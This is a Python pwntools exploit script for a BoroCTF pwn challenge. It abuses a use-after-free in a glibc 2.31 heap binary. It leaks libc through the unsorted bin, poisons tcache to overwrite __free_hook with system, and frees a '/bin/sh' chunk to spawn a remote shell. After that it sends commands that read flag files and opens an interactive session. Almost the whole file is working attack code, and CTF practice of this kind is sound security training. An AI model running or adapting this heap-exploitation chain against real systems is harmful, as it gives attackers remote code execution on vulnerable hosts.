#!/usr/bin/env python3
# Sailing the Seven Seas - BoroCTF pwn
# UAF (free does not NULL the ptr) in glibc 2.31. Remote: ASLR OFF, tcache fd UN-mangled (no safe-linking at runtime).
# Chain: leak libc via unsorted bin -> tcache poison __free_hook=system -> free chunk w/ "/bin/sh".
from pwn import *
import sys

context.binary = ELF("/work/handout/seas_extracted/fleet", checksec=False)
libc = ELF("/work/handout/seas_extracted/sinbad.so.6", checksec=False)
context.log_level = 'info'

LOCAL = False
HOST, PORT = '2vl7azdr4vhf.boroctf.com', 28267

LIBC_LEAK_OFF = 0x1ecbe0   # unsorted-bin fd - libc_base (remote, ASLR off)

def start():
    if LOCAL:
        return process(["/tmp/fleet"], env={})
    return remote(HOST, PORT)

r = start()

def cmd(c):
    r.recvuntil(b'> ')
    r.sendline(str(c).encode())

def commission(i):
    cmd(1); r.recvuntil(b'index: '); r.sendline(str(i).encode())

def scuttle(i):
    cmd(2); r.recvuntil(b'index: '); r.sendline(str(i).encode())

def inspect(i):
    cmd(3); r.recvuntil(b'index: '); r.sendline(str(i).encode())
    r.recvuntil(b'Inspection Results: ')
    return r.recvline().rstrip(b'\n')

def adjust(i, data):
    cmd(4); r.recvuntil(b'index: '); r.sendline(str(i).encode())
    r.recvuntil(b'What we need to do Cap?\n')   # then getchar() eats the \n from sendline above
    r.send(data)   # read(0, fleet[i], 136)
    r.recvuntil(b'a T')

# ---- 1) heap leak (confirm heap base) ----
for i in range(9):
    commission(i)        # idx 0..8 : 0x90 chunks contiguous
scuttle(0)
scuttle(1)               # tcache[0x90]: head=1 -> fd points to chunk0 (raw, un-mangled)
raw = inspect(1)
fd1 = u64(raw.ljust(8, b'\x00'))
chunk0 = fd1             # userdata of chunk0
heapbase = chunk0 - 0x2a0
log.info("chunk0 ud = %#x  heapbase = %#x", chunk0, heapbase)
ud = lambda i: chunk0 + i*0x90

# restore: re-malloc 1 then 0 to empty tcache[0x90] cleanly
commission(1)
commission(0)

# ---- 2) libc leak via unsorted bin ----
# fill tcache[0x90] with 7 (idx 2..8), then free idx0 (lowest, not top-adjacent) -> unsorted
for i in range(2, 9):
    scuttle(i)
scuttle(0)
raw = inspect(0)
libc_leak = u64(raw.ljust(8, b'\x00'))
libc.address = libc_leak - LIBC_LEAK_OFF
log.info("libc_leak = %#x  libc.address = %#x", libc_leak, libc.address)
assert libc.address & 0xfff == 0, "libc base not page-aligned"

free_hook = libc.sym['__free_hook']
system    = libc.sym['system']
log.info("__free_hook = %#x  system = %#x", free_hook, system)

# reclaim everything we touched: re-malloc unsorted(0) and the 7 tcache chunks
commission(0)            # pulls chunk0 back from unsorted (split/exact)
for i in range(2, 9):
    commission(i)        # drain tcache[0x90]
# now all 0..8 allocated again; tcache[0x90] empty

# ---- 3) tcache poison __free_hook ----
# free two 0x90 chunks into tcache: head -> next. Overwrite head's fd (UAF write) to __free_hook.
scuttle(3)               # tail
scuttle(4)               # head=4 -> fd=ud(3)
# UAF-write chunk4's fd to __free_hook
adjust(4, p64(free_hook))
# tcache[0x90]: 4 -> __free_hook
commission(5)            # returns chunk4
commission(6)            # returns __free_hook as a chunk
adjust(6, p64(system))   # __free_hook = system

# ---- 4) trigger: free a chunk whose userdata starts with "/bin/sh" ----
adjust(0, b"/bin/sh\x00")
scuttle(0)               # free(fleet[0]) -> system("/bin/sh")

r.clean(0.5)
r.sendline(b"id; echo PWNED; cat flag*; cat /flag*; ls")
out = r.recvrepeat(2)
print(out.decode(errors='replace'))
r.interactive()
